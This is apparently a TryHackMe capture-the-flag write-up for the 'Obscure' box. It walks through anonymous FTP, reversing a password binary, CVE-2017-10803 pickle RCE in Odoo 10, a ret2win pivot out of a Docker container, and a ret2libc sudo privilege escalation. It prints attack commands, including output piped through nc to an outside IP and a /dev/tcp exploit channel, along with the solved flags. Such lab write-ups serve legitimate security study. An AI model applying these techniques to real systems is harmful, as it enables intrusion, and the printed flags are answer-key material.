# Obscure — TryHackMe

| | |
|---|---|
| **Platform** | TryHackMe |
| **Target IP** | 10.113.131.61 |
| **Difficulty** | Medium |
| **Date** | 2026-12-03 |
| **Result** | ✅ 3/3 flags — container RCE → host pivot → host root |

A layered box. Anonymous **FTP** leaks a binary that reveals an **Odoo 10** admin
password. Odoo admin is turned into code execution with **CVE-2017-10803**
(Database Anonymization pickle deserialization), landing inside a **Docker
container**. From there an internal **ret2win** network service is exploited to
**pivot to the host**, and finally a NOPASSWD-sudo binary is exploited with a
**ret2libc** chain to get **host root**.

---

## Flags

| # | Flag | Where |
|---|------|-------|
| 1 | `THM{1243b64a3a01a8732ccb96217f593520}` | Odoo container — `/var/lib/odoo/flag.txt` |
| 2 | `THM{43b0b68ba2755dd6cac3b8bf5454db94}` | Host user `zeeshan` — `/home/zeeshan/user.txt` |
| 3 | `THM{8bbc6221d009576d37e28acdd9da7aba}` | Host root — `/root/root.txt` |

---

## 1. Recon

```bash
nmap -T4 --min-rate 1000 -p- -sC -sV -oN scans/nmap_report 10.113.131.61
```

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | FTP | vsftpd 3.0.3 (**anonymous allowed**) |
| 22/tcp | SSH | OpenSSH 7.2p2 (Ubuntu) |
| 80/tcp | HTTP | Werkzeug 0.9.6 / Python 2.7.9 → **Odoo 10.0** |

`/` → `/web/login` is an **Odoo** login; `GET /web/database/list` → database **`main`**.

## 2. Anonymous FTP → password binary

```bash
curl ftp://10.113.131.61/pub/ --user anonymous:
#   notice.txt  -> "antisoft.thm security ... temporary password application"
#   password    -> ELF 64-bit, not stripped
```

Reversing `pass()` shows the password is assembled from three stack immediates and
the employee id is the `strcmp` target:

```
"SecurePa" + "ssword12" + "3!"  =>  SecurePassword123!
employee id                     =>  971234596
```

```bash
echo 971234596 | ./password      # remember this next time 'SecurePassword123!'
```

## 3. Odoo admin login

Password fails on SSH; it authenticates to Odoo as administrator (XML-RPC):

```
db=main   login=admin@antisoft.thm   password=SecurePassword123!   -> uid=1
```

## 4. Foothold — CVE-2017-10803 (Odoo 10 admin RCE)

Odoo's **Database Anonymization** module `pickle.loads()`es an admin-supplied file
in `reverse_anonymize_database()` → arbitrary code execution as `odoo`. Fully
automated over XML-RPC in [`exploit/odoo_rce.py`](exploit/odoo_rce.py):

1. `button_immediate_install` the `anonymization` module.
2. `anonymize_database()` → state becomes *anonymized*.
3. Create a wizard with `file_import` = malicious pickle (`os.system(cmd)`) and call
   `reverse_anonymize_database()`.

```bash
python3 exploit/odoo_rce.py '<cmd> | nc 192.168.178.62 4445'
# uid=105(odoo)  hostname b8a9bbf1f380  -> inside a Docker container (172.17.0.3)
```

→ `/var/lib/odoo/flag.txt` = **flag 1**.

## 5. Container internals + pivot to the host

From the container, the Docker network is reachable (bash `/dev/tcp` sweep):

```
we are 172.17.0.3
172.17.0.1 (gateway/HOST): 21,22,80, and 4444  <-- 4444 not exposed externally
172.17.0.3: 8069 (odoo)
```

`172.17.0.1:4444` serves the **same ret2win binary as a network service**. There is
also a SUID copy `/ret` in the container (same binary).

### ret2win (binary `ret`)

```
win()  @ 0x400646  -> system("/bin/sh")
vuln() @ 0x400675  -> gets(buf[rbp-0x80])   # 128-byte buf, no canary, no PIE
```

- Return address offset = **136**; overwrite with `win` (`0x400646`).
- **Gotcha:** `gets()` slurps all of stdin into libc's buffer, so a shell spawned by
  `win()` sees EOF immediately. Fix: send the shell commands **after a short delay**
  so they reach `/bin/sh` fresh.

Exploiting `172.17.0.1:4444` through the container (payload, then delayed commands,
relaying output back):

```bash
exec 3<>/dev/tcp/172.17.0.1/4444
printf '<padding+win>' >&3 ; sleep 2 ; echo '<commands>' >&3 ; cat <&3
# uid=1000(zeeshan) groups=...,27(sudo)  host 'hydra'
```

→ `/home/zeeshan/user.txt` = **flag 2**.

## 6. Privesc to host root — ret2libc (`/exploit_me`)

`zeeshan` sudo rights:

```
(ALL : ALL) ALL                      # needs a password (unknown)
(root) NOPASSWD: /exploit_me          # <-- free root-run of a binary
```

`/exploit_me` (`exploit_me.c`): `setuid(0); puts(); gets(buf[rbp-0x20])` — offset
**40**, NX on, no PIE, no canary, **no `win`/`system`/`/bin/sh`** → classic
**ret2libc**. Since it runs as root and `setuid(0)`s, a shell is root.

[`exploit/pwn_exploit_me.py`](exploit/pwn_exploit_me.py) (runs on the host):

1. Parses the host libc for `puts`/`system` offsets, `/bin/sh`, and a `pop rdi; ret`
   gadget.
2. **Stage 1 (leak):** `ret2csu` → `puts(puts@got)` → return to `main`.
3. Reads the leaked `puts`, computes libc base.
4. **Stage 2:** `pop rdi; ret` → `&"/bin/sh"` → `system`.

**Two key gotchas solved in the script:**
- Host `python3` is 3.5 → **no f-strings**.
- A piped stdout is **fully buffered**, so the leak never flushes → run the target
  under a **raw PTY** (`os.openpty` + `tty.setraw`) for line-buffered output.

```
[+] leak=0x7ff2bbf826a0 base=0x7ff2bbf13000 system=0x7ff2bbf583a0
# uid=0(root) gid=0(root) groups=0(root)
```

→ `/root/root.txt` = **flag 3**.

---

## Kill chain

```
FTP anon ─▶ reverse `password` ─▶ SecurePassword123!
        ─▶ Odoo admin (admin@antisoft.thm)
        ─▶ CVE-2017-10803 pickle RCE ─▶ odoo shell (container 172.17.0.3)  [flag 1]
        ─▶ internal ret2win svc 172.17.0.1:4444 ─▶ zeeshan on host 'hydra' [flag 2]
        ─▶ sudo NOPASSWD /exploit_me ─▶ ret2libc ─▶ root                   [flag 3]
```

## Artifacts

```
scans/    nmap_report, nmap_fullscan.log
loot/     creds.txt, flags.txt, notice.txt, password (FTP bin), ret (ret2win bin),
          exploit_me (ret2libc target)
exploit/  odoo_rce.py           (CVE-2017-10803)
          pwn_exploit_me.py     (ret2libc for /exploit_me, PTY-driven)
          run_host_pwn.sh        (deploy+run pwn over the double pivot)
          obscure_key[.pub]      (generated; not needed in the end)
```

## Notes / cleanup

- Exploiting CVE-2017-10803 **anonymized the `main` Odoo database** and left the
  `anonymization` module installed — expected side effects on a throwaway CTF box.
- `172.17.0.1:4444` is only reachable from inside the Docker network, so every host
  exploitation step is tunnelled through the Odoo-container RCE.
